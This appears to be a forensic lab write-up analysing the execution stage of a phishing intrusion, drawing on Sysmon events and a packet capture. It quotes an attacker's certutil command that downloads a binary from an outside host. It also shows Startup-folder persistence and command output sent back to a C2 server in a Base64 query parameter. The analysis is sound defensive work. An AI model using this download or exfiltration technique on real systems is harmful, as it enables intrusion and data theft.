# Stage 2 - Execution

Execution of the payload followed the document macro within the same minute, and this stage is where the archive and the second-stage binaries reach the disk.

## What the telemetry shows

**1. An archive is written into the user's Startup folder (Sysmon Event ID 11).**

Sysmon attributes the file creation to `C:\Windows\SysWOW64\sdiagnhost.exe`, process id 2628, running as `TEMPEST\benimaru`:

- TargetFilename: `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.zip`
- CreationUtcTime: `2022-06-20 17:13:37.822`
- RuleName: `T1023`

Writing into `Startup` is the persistence decision, not an incidental download. Anything placed in that folder runs at logon for that user. The writing process being a Windows diagnostic binary in `SysWOW64` is what makes the event worth pulling out of the 2,559 Sysmon records.

Evidence: [childprocess1.png.png](../../Evidence/03-Stage-2-Execution/childprocess1.png.png)

**2. `certutil` is used as the downloader (Sysmon Event ID 1).**

The command line recorded for the child process:

```
"C:\Windows\system32\certutil.exe" -urlcache -split -f http://phishteam.xyz/02dcf07/first.exe C:\Users\Public\Downloads\first.exe
```

`certutil -urlcache -split -f` fetches a remote file with a binary that is already on every Windows host, so the download needs no added tooling. The destination is `C:\Users\Public\Downloads`, a directory every local user can write to. The same view shows `whoami.exe` in the following rows, so the operator's enumeration starts immediately after the download.

Evidence: [childprocess2.png.png](../../Evidence/03-Stage-2-Execution/childprocess2.png.png)

**3. The downloaded binary resolves the C2 domain (Sysmon Event ID 22).**

Filtered on the image `C:\Users\Public\Downloads\first.exe`, process id 8948, Sysmon records a DNS query with:

- QueryName: `resolvecyber.xyz`
- QueryStatus: `0`
- QueryResults: `64:ff9b::a747:dea2;;ffff:167.71.222.162;`

The `ffff:` form is the IPv4 answer carried in an IPv4-mapped IPv6 address, so the host resolved the domain to `167.71.222.162` and reached it over IPv4. The filter matches 27 rows, which is the query repeating rather than one lookup.

Evidence: [resolver.domain4.png](../../Evidence/03-Stage-2-Execution/resolver.domain4.png)

**4. The capture shows the host talking to that address (Brim).**

Query `http resolvecyber.xyz | sort ts` over `capture.pcapng` (152.1 KB, 19 minutes of traffic, window Jun 20 2022 17:11:26 to 17:30:51) returns requests from `192.168.254.107` to `167.71.222.162:80` starting at `17:15:14.306`, with the URI `/9ab62b5` and then `/9ab62b5?q=...`.

Evidence: [resolver.malicious.domain3.png.png](../../Evidence/03-Stage-2-Execution/resolver.malicious.domain3.png.png)

**5. The `q` parameter is Base64, and it carries command output.**

Decoded with CyberChef's From Base64 operation, the first captured value reads `whoami - tempest\benimaru`. The query string is not a random identifier; it is the result of a command being sent back to the server. The full command sequence is in [05 - Internal Reconnaissance](../05-Internal-Reconnaissance/analysis.md).

Evidence: [command.1.png.png](../../Evidence/05-Internal-Reconnaissance/command.1.png.png)

## Ordering

The order above rests on the packet capture and the Brim timestamps, which are legible to the millisecond. The `UtcTime` values inside the Timeline Explorer payload column are not reliably legible at this resolution, so they are not used to sequence events here. The host does record two Sysmon events of type 2 (file creation time changed), so file timestamps on this machine are not all original either.

## What this does not show

- No hash or signature for `first.exe`. The repository holds no sample, so the binary cannot be characterised beyond the fact that it resolved the C2 domain.
- The contents of `update.zip` are not recorded. The telemetry shows the archive being written, not what was inside it.
- Nothing here shows how the archive's contents executed at logon. That step is inferred from the file's location, not observed in this evidence.
